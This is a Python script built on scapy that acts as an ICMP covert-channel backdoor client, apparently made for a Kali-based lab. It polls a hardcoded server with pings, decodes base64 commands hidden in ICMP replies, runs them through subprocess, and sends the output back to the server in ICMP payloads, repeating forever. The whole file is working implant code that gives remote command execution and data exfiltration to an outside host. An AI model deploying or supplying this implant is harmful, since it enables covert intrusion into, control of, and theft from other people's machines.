#!/usr/bin/env python3
from scapy.all import *
import base64
import subprocess
import time

SERVER_IP = "192.168.206.217"  # Replace with your actual Kali IP

def get_command():
    def handle_reply(packet):
        if packet.haslayer(ICMP) and packet[ICMP].type == 0:
            try:
                raw_payload = bytes(packet[Raw]).decode(errors='ignore')
                print(f"[DEBUG] Received raw ICMP payload: {repr(raw_payload)}")

                cmd = base64.b64decode(raw_payload).decode()
                print(f"[DEBUG] Decoded command: {cmd}")

                output = subprocess.getoutput(cmd)[:1000]
                print(f"[DEBUG] Command output: {repr(output)}")

                encoded_output = base64.b64encode(output.encode()).decode().strip()
                print(f"[DEBUG] Sending response: RESP:{encoded_output[:60]}...")

                send(IP(dst=SERVER_IP)/ICMP(type=8)/Raw(load=f"RESP:{encoded_output}"), verbose=False)
                return True
            except Exception as e:
                print(f"[!] Error in handle_reply: {e}")
        return False

    print("[DEBUG] Sending ping_check to server")
    send(IP(dst=SERVER_IP)/ICMP(type=8)/Raw(load="ping_check"), verbose=False)

    print("[DEBUG] Listening for command...")
    packets = sniff(filter=f"icmp and src host {SERVER_IP}", count=1, timeout=5)
    if packets:
        for pkt in packets:
            if handle_reply(pkt):
                break
    else:
        print("[DEBUG] No command received this cycle")

    time.sleep(3)

while True:
    get_command()
